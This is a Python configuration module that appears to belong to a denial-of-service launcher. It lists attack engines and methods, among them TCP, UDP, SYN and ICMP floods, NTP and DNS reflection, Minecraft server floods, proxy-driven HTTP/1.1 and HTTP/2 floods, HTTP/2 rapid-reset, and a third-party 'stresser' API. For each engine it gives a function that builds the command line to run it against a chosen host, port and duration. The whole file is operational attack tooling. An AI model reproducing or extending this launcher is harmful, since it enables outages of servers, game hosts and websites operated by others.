ENGINES = {
    "nuke": {
        "label": "nuke.py  (L4)",
        "desc":  "L4 flood — TCP/UDP/SYN/ICMP/reflection",
        "methods": {
            "tcp": ("🔌","TCP flood"), "udp": ("📡","UDP flood"),
            "syn": ("⚡","SYN flood"), "icmp": ("🏓","ICMP flood"),
            "cps": ("🔁","Connections/sec"), "connection": ("🔗","Connection flood"),
            "mem": ("💾","Memory stress"), "ntp": ("⏰","NTP reflection"),
            "dns": ("🌐","DNS reflection"), "mcbot": ("🟩","MC bot join"),
            "minecraft": ("🟩","Minecraft flood"), "mcpe": ("🟩","MC Pocket"),
        },
        "needs_proxy": True, "needs_port": True,
        "build": lambda m,t,dur,port: ["python","nuke.py",m,t["host"],str(t["port"]),str(dur)],
    },
    "elite": {
        "label": "elite-tool.py  (games / L4 / L7)",
        "desc": "Multi-game and classic L4/L7",
        "methods": {"game": ("🎮","Game attack"), "l4": ("⚡","L4 flood"), "l7": ("🌐","L7 flood")},
        "needs_proxy": True, "needs_port": True,
        "build": lambda m,t,dur,port: ["python","elite-tool.py",m,t["host"],str(t["port"]),str(dur)],
    },
    "stress": {
        "label": "free-ip-stresser.py  (API)",
        "desc": "rebirthstress.cc API",
        "methods": {"4": ("⚡","Layer 4"), "7": ("🌐","Layer 7")},
        "needs_proxy": False, "needs_port": True,
        "build": lambda m,t,dur,port: ["python","free-ip-stresser.py",m,t["host"],str(t["port"]),str(dur)],
    },
    "mc": {
        "label": "mcddosv2.py  (Minecraft)",
        "desc": "Minecraft-specific floods",
        "methods": {
            "udp-spam": ("📡","UDP spam"), "udp-handshake": ("🤝","UDP handshake"),
            "udp-query": ("❓","UDP query"), "tcp-connect": ("🔌","TCP connect"),
            "tcp-join": ("🚪","TCP join"), "tcp-login": ("🔑","TCP login"),
            "http-status": ("🌐","HTTP status"), "http-query": ("❓","HTTP query"),
        },
        "needs_proxy": True, "needs_port": True,
        "build": lambda m,t,dur,port: ["python","mcddosv2.py",m,t["host"],str(t["port"]),str(dur)],
    },
    "pv": {
        "label": "pv_http.js  (L7)",
        "desc": "HTTP/1.1·2·3 with attack modes",
        "methods": {
            "none": ("🌐","HTTP flood"),
            "rapid-reset": ("💥","Rapid reset"),
            "madeyoureset": ("💥","Made-you-reset"),
        },
        "needs_proxy": True, "needs_port": True,
        "build": lambda m,t,dur,port: [
            "node","pv_http.js","--url",f"http://{t['host']}:{t['port']}",
            "--time",str(max(1,dur//60)),"--conc","50","--attack",m,
        ],
    },
    "h1": {
        "label": "HTTP1.js", "desc": "HTTP/1.1 via proxy",
        "methods": {"GET": ("🌐","HTTP/1.1 flood")},
        "needs_proxy": True, "needs_port": True,
        "build": lambda m,t,dur,port: [
            "node","HTTP1.js","GET",f"http://{t['host']}:{t['port']}",
            "proxies.txt",str(dur),"64","4",
        ],
    },
    "h2": {
        "label": "HTTP2.js", "desc": "HTTP/2 via proxy",
        "methods": {"GET": ("🌐","HTTP/2 flood")},
        "needs_proxy": True, "needs_port": True,
        "build": lambda m,t,dur,port: [
            "node","HTTP2.js","GET",f"http://{t['host']}:{t['port']}",
            "proxies.txt",str(dur),"64","4",
        ],
    },
    "load": {
        "label": "loadtester.js", "desc": "Generic load tester",
        "methods": {"GET": ("🌐","HTTP load")},
        "needs_proxy": False, "needs_port": True,
        "build": lambda m,t,dur,port: [
            "node","loadtester.js",f"http://{t['host']}:{t['port']}","-d",str(dur),"-c","50",
        ],
    },
    "rr": {
        "label": "rapid-reset.js", "desc": "HTTP/2 rapid-reset",
        "methods": {"GET": ("💥","Rapid reset")},
        "needs_proxy": False, "needs_port": True,
        "build": lambda m,t,dur,port: [
            "node","rapid-reset.js",f"http://{t['host']}:{t['port']}",str(dur),
        ],
    },
    "slayer": {
        "label": "Slayer.go", "desc": "Go-based tester",
        "methods": {"run": ("🌐","Custom run")},
        "needs_proxy": False, "needs_port": True,
        "build": lambda m,t,dur,port: [
            "./slayer","-url",f"http://{t['host']}:{t['port']}","-d",str(dur),"-c","100",
        ],
    },
}

def method_name(engine: str, m: str) -> str:
    return ENGINES[engine]["methods"][m][1]